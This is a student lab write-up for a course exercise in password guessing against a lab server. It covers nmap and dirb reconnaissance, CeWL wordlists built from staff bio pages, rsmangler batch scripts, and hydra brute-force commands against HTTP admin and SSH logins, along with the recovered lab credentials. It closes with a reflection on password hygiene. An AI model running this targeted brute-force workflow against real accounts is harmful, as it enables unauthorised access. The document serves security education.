# SEC-335 Lab 5.1 - Password Guessing Week 5
> **Target server:** `10.0.5.21`  
> **Shire DNS server:** `10.0.5.202`

---

## 📋 Table of Contents

- [Deliverable 1 — DNS Lookup hostname](#deliverable-1--dns-lookup-hostname)
- [Deliverable 2 — Scan for listening TCP services and versions](#deliverable-2--scan-for-listening-tcp-services-and-versions)
- [Deliverable 3 — Hidden directories dirb no recursion](#deliverable-3--hidden-directories-dirb-no-recursion)
- [Deliverable 4 — Protected directory prompt](#deliverable-4--protected-directory-prompt)
- [Wordlist generation CEWL capitalized words only](#-wordlist-generation-cewl-capitalized-words-only)
- [Password mangling rsmangler settings](#-password-mangling-rsmangler-settings)
- [Deliverable 5 — HTTP admin results](#deliverable-5--http-admin-results)
- [Deliverable 6 — SSH results](#deliverable-6--ssh-results)
- [Reflection](#-reflection)

---

## 🔍 Deliverable 1 — DNS Lookup hostname

Used Shire DNS to reverse lookup the hostname for `10.0.5.21`.
```bash
nslookup 10.0.5.21 10.0.5.202
```

**Evidence:**

<img width="374" height="75" alt="{D98946E9-0D77-4EE0-B814-C7165F60151B}" src="https://github.com/user-attachments/assets/ac17046d-2a51-481b-9b97-0896e7d51f47" />

---

## 🔍 Deliverable 2 — Scan for listening TCP services and versions

Ran a full TCP scan with default scripts and version detection.
```bash
sudo nmap -sC -sV -p- -T4 10.0.5.21 -oN nmap-10.0.5.21.txt
```

**What this gave me:**

- Found open ports and service versions.
- Confirmed the web server is on port 80 and SSH is on port 22.

**Evidence:**

<img width="626" height="316" alt="{1AEC4AD6-DD7A-4EBD-82D2-FDC54F07982C}" src="https://github.com/user-attachments/assets/00fb6a09-5df5-45d7-b523-f28ff9a9a11c" />


---

## 🔍 Deliverable 3 — Hidden directories dirb no recursion

Scanned the web server for hidden directories and turned recursion off.
```bash
dirb http://10.0.5.21/ /usr/share/wordlists/dirb/common.txt -r -o dirb-common.txt
```

**Evidence:**

<img width="625" height="456" alt="{4DB552C4-D866-4112-9782-45898FAB8A25}" src="https://github.com/user-attachments/assets/fa96c8ec-b6e5-45af-9e30-ed23d2de5893" />


---

## 🔍 Deliverable 4 — Protected directory prompt

Opened the admin protected directory in a browser to capture the authentication prompt.

**Example:**
```
http://10.0.5.21/admin/
```

**Evidence:**

<img width="628" height="232" alt="{9AE9C47C-4492-4E44-B32F-8B6AC9F3340E}" src="https://github.com/user-attachments/assets/dfa7b936-a44b-4b50-b84d-be1a7a0313a3" />

---

## 📝 Wordlist generation CEWL capitalized words only

Used CEWL to crawl each staff bio page and filtered output to keep only words starting with a capital letter.
```bash
cewl -d 2 -m 4 http://10.0.5.21/bios/frodo   | grep -E '^[A-Z][A-Za-z]+$' | sort -u > frodo.cap.txt
cewl -d 2 -m 4 http://10.0.5.21/bios/pippin  | grep -E '^[A-Z][A-Za-z]+$' | sort -u > pippin.cap.txt
cewl -d 2 -m 4 http://10.0.5.21/bios/bilbo   | grep -E '^[A-Z][A-Za-z]+$' | sort -u > bilbo.cap.txt
cewl -d 2 -m 4 http://10.0.5.21/bios/samwise | grep -E '^[A-Z][A-Za-z]+$' | sort -u > samwise.cap.txt
```

**Checked sizes:**
```bash
wc -l *.cap.txt
```

**Why I did this:**

Bio pages contain unique names, places, and proper nouns that people often reuse in passwords. Filtering to capitalized words reduces noise and keeps the list targeted.

---

## 🔧 Password mangling rsmangler settings

I used rsmangler to generate password variations that stay in a realistic length range of 9 to 12 characters. When mangling, I recommend working with no more than five base words at a time. Pick five strong, unique words from the bio list, save them into a separate .txt file, and mangle that smaller file. This keeps the output wordlist manageable and makes testing much faster. If you mangle a large list all at once, rsmangler creates a huge number of variations, which can drastically slow down password guessing and may take hours or even more than a day to finish.

**Command format used:**
```bash
rsmangler -m 9 -x 12 -f <input-file> > <output-file>
```
<img width="852" height="450" alt="{166A2E02-D1F2-4AC6-A198-9C2D409608F8}" src="https://github.com/user-attachments/assets/e49aac4e-76b6-4577-ab83-87ccb826e234" />

### Option 1 — Batch mangling into one output file

**What it does:**

- Reads `target.cap.txt`
- Processes 5 words at a time
- Runs rsmangler on those 5 words
- Appends output into one file `target.mangled.txt`
- Repeats until all words from the cap list are processed

**Why this can be slow:**

This strategy can create a very large combined wordlist. If you test logins against that full list, it can take many hours or even more than a day, depending on service speed and rate limiting. The upside is that it is low-effort once it starts, since you can run the Hydra command in your VM, let it work in the background, and check back later to see if it found a valid username and password.

**Script: batch_mangle_5_onefile_nosmall.sh**
```bash
#!/usr/bin/env bash
set -euo pipefail

TARGET="${1:-}"
if [[ -z "$TARGET" ]]; then
  echo "Usage: $0 {samwise|frodo|pippin|bilbo}"
  exit 1
fi

CAP="${TARGET}.cap.txt"
MANGLED="${TARGET}.mangled.txt"

MIN=9
MAX=12
BATCH=5

if [[ ! -f "$CAP" ]]; then
  echo "[!] Missing $CAP in $(pwd)"
  exit 1
fi

TOTAL_LINES="$(grep -cve '^[[:space:]]*$' "$CAP")"
if [[ "$TOTAL_LINES" -eq 0 ]]; then
  echo "[!] $CAP has no usable words."
  exit 1
fi

: > "$MANGLED"

TMP="$(mktemp)"
cleanup() { rm -f "$TMP"; }
trap cleanup EXIT

start=1
while [[ "$start" -le "$TOTAL_LINES" ]]; do
  end=$((start + BATCH - 1))
  grep -v '^[[:space:]]*$' "$CAP" | sed -n "${start},${end}p" > "$TMP"
  sed -i -e '$a\' "$TMP"
  rsmangler -m "$MIN" -x "$MAX" -f "$TMP" >> "$MANGLED"
  start=$((start + BATCH))
done

echo "[+] Wrote $MANGLED (lines: $(wc -l < "$MANGLED"))"
```

**Run example:**
```bash
chmod +x batch_mangle_5_onefile_nosmall.sh
./batch_mangle_5_onefile_nosmall.sh pippin
```

---

### Option 2 — Batch mangling into many smaller files

**What it does:**

- Reads `target.cap.txt`
- Processes 5 words at a time
- Runs rsmangler on those 5 words
- Writes each batch to its own file like `target.mangled.batch01.txt`
- Uses a temp file so it does not output a small text file

**Why this can be faster:**

You can start by testing the smaller batch files first. If you get a hit early, you can stop without having to work through a huge combined wordlist. This is usually faster overall, but it is more manual because you will generate many mangled batch files and you have to run your Hydra command against each file one at a time until you find a valid password.

**Script: batch_mangle_5_multifile_nosmall.sh**
```bash
#!/usr/bin/env bash
set -euo pipefail

TARGET="${1:-}"
if [[ -z "$TARGET" ]]; then
  echo "Usage: $0 {samwise|frodo|pippin|bilbo}"
  exit 1
fi

CAP="${TARGET}.cap.txt"

MIN=9
MAX=12
BATCH=5

if [[ ! -f "$CAP" ]]; then
  echo "[!] Missing $CAP in $(pwd)"
  exit 1
fi

TOTAL_LINES="$(grep -cve '^[[:space:]]*$' "$CAP")"
if [[ "$TOTAL_LINES" -eq 0 ]]; then
  echo "[!] $CAP has no usable words."
  exit 1
fi

TMP="$(mktemp)"
cleanup() { rm -f "$TMP"; }
trap cleanup EXIT

batch_num=1
start=1

while [[ "$start" -le "$TOTAL_LINES" ]]; do
  end=$((start + BATCH - 1))
  grep -v '^[[:space:]]*$' "$CAP" | sed -n "${start},${end}p" > "$TMP"
  sed -i -e '$a\' "$TMP"
  OUT_BATCH=$(printf "%s.mangled.batch%02d.txt" "$TARGET" "$batch_num")
  rsmangler -m "$MIN" -x "$MAX" -f "$TMP" > "$OUT_BATCH"
  echo "[+] Wrote $OUT_BATCH (lines: $(wc -l < "$OUT_BATCH"))"
  start=$((start + BATCH))
  batch_num=$((batch_num + 1))
done
```

**Run example:**
```bash
chmod +x batch_mangle_5_multifile_nosmall.sh
./batch_mangle_5_multifile_nosmall.sh pippin
```

---

## 🔐 Deliverable 5 — HTTP admin results

**Target:** `http-get://10.0.5.21/admin/`  
**Tool:** hydra http-get  
**Result:** Successfully authenticated to the admin directory with 3 staff accounts.

### Command used:
```bash
hydra -l (traget-name) -P (mangled.txt-file-name) -t 4 http-get://10.0.5.21/admin
```

### Accounts validated for HTTP:

| Username | Password |
|----------|----------|
| `frodo` | `1Brandywine` |
| `bilbo` | `Rivendell07` |
| `pippin` | `adminPippin` |

**Evidence:**

<img width="622" height="323" alt="{A6D0B477-4832-4DB0-8C1B-5EDCE3E47D06}" src="https://github.com/user-attachments/assets/b1a888df-7541-4594-ac2e-3d2143731ba7" />
<img width="632" height="171" alt="{51879982-2FB2-42C8-BC9B-8EAC4B9884C7}" src="https://github.com/user-attachments/assets/a062cb3f-f76a-4f04-a343-92abd7d2f798" />

---

## 🔑 Deliverable 6 — SSH results

**Target:** `10.0.5.21:22`  
**Tool:** hydra ssh  
**Result:** Successfully guessed SSH credentials for at least 3 Linux accounts.

### Command used:
```bash
sudo hydra -l (traget-frist.lastname) -P (mangled.txt-file-name) 10.0.5.21 -t 4 ssh
```

### Accounts validated for SSH:

| Username | Password |
|----------|----------|
| `samwise.gamgee` | `Mallorn79` |
| `bilbo.baggins` | `Frodo2013` |
| `frodo.baggins` | `Strider2020` |
| `peregrin.took` | `28Peregrin` |

**Evidence:**

<img width="626" height="443" alt="{2A290E6B-84E9-4268-BB2E-A6B4DA50436C}" src="https://github.com/user-attachments/assets/8d1cd848-c72f-492c-871b-1561b995dfdc" />

---

## 💡 Reflection

**Are your own passwords guessable?**  
They can be if they include personal details, names, places, or common patterns. This lab showed how quickly words from public bios can be turned into targeted guesses.

**Are they repeated over multiple systems and services?**  
Reusing passwords increases risk because one compromise can lead to access on multiple systems. A different password per service is much safer.

**Are they included in lists such as rockyou?**  
If a password uses common words or basic variations, it might already be in cracking lists. Even if not exact, simple variations are easy to generate.

**How can you improve your password tradecraft?**  
Use long passphrases, avoid personal references, use a password manager, and enable MFA. Longer unique passwords reduce the chance of guessing.

**What are you doing right?**  
Validating results and keeping detailed evidence is the right workflow. It prevents false positives and makes the lab reproducible.

---